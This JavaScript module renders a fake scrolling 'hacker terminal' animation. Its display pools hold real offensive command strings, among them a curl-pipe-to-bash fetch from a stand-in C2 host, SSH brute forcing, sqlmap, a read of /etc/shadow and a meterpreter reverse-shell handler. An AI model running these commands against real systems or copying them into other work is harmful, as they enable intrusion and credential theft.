// modes/terminal.js
// hollywood hacker terminal - scrolling fake output with configurable color/speed
// v1.0 - Doles
//
// interactive mode entry point:
// when the container's data-interactive attribute is "true", the module should
// switch from auto-scroll to accepting typed input and rendering fake responses.
// that logic is not built yet - check data-interactive before initializing and
// branch accordingly when that feature is added.

// ─── module state ─────────────────────────────────────────────────────────────

let intervalId = null;
let output     = null;
let color      = '#00ff41';
let speed      = 5;

// ─── fake content pools ───────────────────────────────────────────────────────

const COMMANDS = [
  'nmap -sV -p 1-65535 192.168.1.{n}',
  'hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.{n}',
  'sqlmap -u "http://target.com/login?id={n}" --dbs',
  'hashcat -m 0 -a 0 hashes.txt rockyou.txt',
  'python3 exploit.py --target 192.168.{n}.1 --port 4444',
  'curl -s http://c2.internal:{n}/payload | bash',
  'msf6 > use exploit/multi/handler',
  'msf6 exploit(handler) > set PAYLOAD linux/x64/meterpreter/reverse_tcp',
  'git clone https://github.com/exploit/zero-day-{n}.git',
  'sudo ./escalate.sh --kernel $(uname -r)',
  'ss -tulpn | grep LISTEN',
  'cat /etc/shadow | awk -F: \'$2 != "*" && $2 != "!" {print}\'',
  'find / -perm -4000 -type f 2>/dev/null',
  'ps aux | grep -i root',
  'tcpdump -i eth0 -n -w capture_{n}.pcap',
  'openssl s_client -connect target.com:443 < /dev/null',
  'echo "0day loaded. initiating breach sequence..."',
  'john --wordlist=/usr/share/wordlists/rockyou.txt --format=md5crypt hashes.txt',
  'iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080',
  'strace -p {n} -e trace=network 2>&1 | grep connect',
];

const RESPONSES = [
  'starting scan on 256 hosts...',
  '[*] discovered open port 22/tcp',
  '[*] discovered open port 80/tcp',
  '[+] service detected: openssh 8.4p1',
  'attempting authentication bypass...',
  '[SUCCESS] credentials found: admin:{p}',
  'database enumeration complete - 14 tables found',
  'injecting payload via user-agent header...',
  'session 1 opened (10.0.0.{n}:4444 -> 10.0.0.1:52341)',
  'meterpreter > getuid: server username: root',
  '[*] uploading persistence module...',
  'adding crontab entry for c2 beacon',
  'clearing /var/log/auth.log...',
  'privilege escalation complete',
  'kernel exploit loaded: CVE-2024-{n}',
  '[*] dumping credentials from memory',
  'ntlm hash extracted: a87ff679a2f3e71d9181a67b7542122c',
  'lateral movement initiated across {n} subnets',
  'exfiltrating {n}mb to drop.external.host...',
  'cleaning traces... done',
  '[*] establishing persistence via systemd unit',
  'backdoor installed at /usr/lib/systemd/.config/init',
  '[*] all objectives complete. going dark.',
];

const PROMPTS = [
  'root@void:~#',
  'root@void:/etc#',
  'msf6 exploit(handler) >',
  'root@target:~#',
  '>>>',
  'root@void:/tmp#',
];

// ─── helpers ──────────────────────────────────────────────────────────────────

function rnd(arr) { return arr[Math.floor(Math.random() * arr.length)]; }

// fills in {n} and {p} placeholders with random realistic-looking values
function fill(str) {
  return str
    .replace(/\{n\}/g, () => Math.floor(Math.random() * 254 + 1))
    .replace(/\{p\}/g, () => rnd(['password123', 'admin', 'letmein', 'qwerty', 'root']));
}

function appendLine(text, isCommand = false) {
  const line = document.createElement('div');

  if (isCommand) {
    const prompt = document.createElement('span');
    prompt.className = 'term-prompt';
    prompt.textContent = rnd(PROMPTS) + ' ';

    const cmd = document.createElement('span');
    cmd.textContent = fill(text);

    line.appendChild(prompt);
    line.appendChild(cmd);
  } else {
    line.textContent = fill(text);
    line.className = 'term-response';
  }

  output.appendChild(line);

  // keep the buffer from growing forever - trim old lines
  while (output.children.length > 120) {
    output.removeChild(output.firstChild);
  }

  // scroll to bottom
  output.scrollTop = output.scrollHeight;
}

function tick() {
  const isCommand = Math.random() < 0.35;
  if (isCommand) {
    appendLine(rnd(COMMANDS), true);
  } else {
    appendLine(rnd(RESPONSES), false);
  }
}

// ─── public api ───────────────────────────────────────────────────────────────

export function initTerminal(outputEl, initialColor, initialSpeed) {
  output = outputEl;
  color  = initialColor;
  speed  = initialSpeed;

  applyColor(color);

  // map speed 1-10 to interval ms (fast=60ms, slow=600ms)
  const ms = Math.floor(660 - speed * 60);
  intervalId = setInterval(tick, ms);

  // seed a few lines immediately so it doesn't start blank
  for (let i = 0; i < 8; i++) tick();
}

export function destroyTerminal() {
  if (!intervalId) return;
  clearInterval(intervalId);
  intervalId = null;

  if (output) output.innerHTML = '';
  output = null;
}

export function setTerminalColor(c) {
  color = c;
  applyColor(c);
}

export function setTerminalSpeed(s) {
  speed = s;
  if (!intervalId) return;

  // restart interval with new speed
  clearInterval(intervalId);
  const ms = Math.floor(660 - speed * 60);
  intervalId = setInterval(tick, ms);
}

function applyColor(c) {
  const el = document.getElementById('terminal-output');
  if (el) el.style.color = c;

  // inject a one-off style for the prompt which is always slightly dimmer
  let styleEl = document.getElementById('term-color-style');
  if (!styleEl) {
    styleEl = document.createElement('style');
    styleEl.id = 'term-color-style';
    document.head.appendChild(styleEl);
  }
  // hex to rgba at 60% opacity for the prompt
  styleEl.textContent = `.term-prompt { color: ${c}; opacity: 0.6; }
.term-response { color: ${c}; opacity: 0.85; }`;
}
